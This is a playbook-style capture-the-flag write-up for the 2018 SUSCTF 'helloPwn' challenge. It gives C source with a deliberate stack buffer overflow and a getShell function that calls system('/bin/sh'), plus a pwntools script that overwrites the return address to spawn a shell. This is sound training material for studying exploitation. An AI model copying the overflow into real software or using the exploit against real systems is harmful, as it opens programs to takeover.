# helloPwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A8B60CD7C4AEF6E5`
> Repository: susers/Writeups
> Original path: 2018/SUSCTF/Pwn/helloPwn/Writeup.md
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/SUSCTF/Pwn/helloPwn/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for helloPwn.

## Concept

Reproduce the documented solution for helloPwn and recover the flag.

## Objective

Reproduce the documented solution for helloPwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Steps
- Steps (command 2)

## Tools

python, pwntools, gdb

## Phases

### analysis: Steps

source

```c
#include 
#include 
#include 

void vuln(){
 char buf[64];
 read(STDIN_FILENO,buf,128);
}

void getShell(){
 char *cmd="/bin/sh";
 system(cmd);
}

int main(int argc, char const *argv[])
{
 write(STDOUT_FILENO,"Welcome the Pwn World,follow me!\n",40);
 vuln();
 // getShell();
 return 0;
}
```

### analysis: Steps (command 2)

source

```python
from pwn import *

pwn_file = "a.out"  
binary = ELF(pwn_file)
#libc = ELF('')

context.terminal = ['tmux', 'splitw', '-h']
if args['REMOTE']:
    io = remote('127.0.0.1', 12345)
elif '-g' in sys.argv[1:]:
    io = process(pwn_file)
    gdb.attach(io)
else:
    io = process(pwn_file)

offset = 72
address = binary.symbols['getShell']

io.recv()
payload = 'A' * offset + p64(address)
io.send(payload)
io.interactive()
```

## Source

- Repository: `susers/Writeups`
- Path: `2018/SUSCTF/Pwn/helloPwn/Writeup.md`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/SUSCTF/Pwn/helloPwn/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
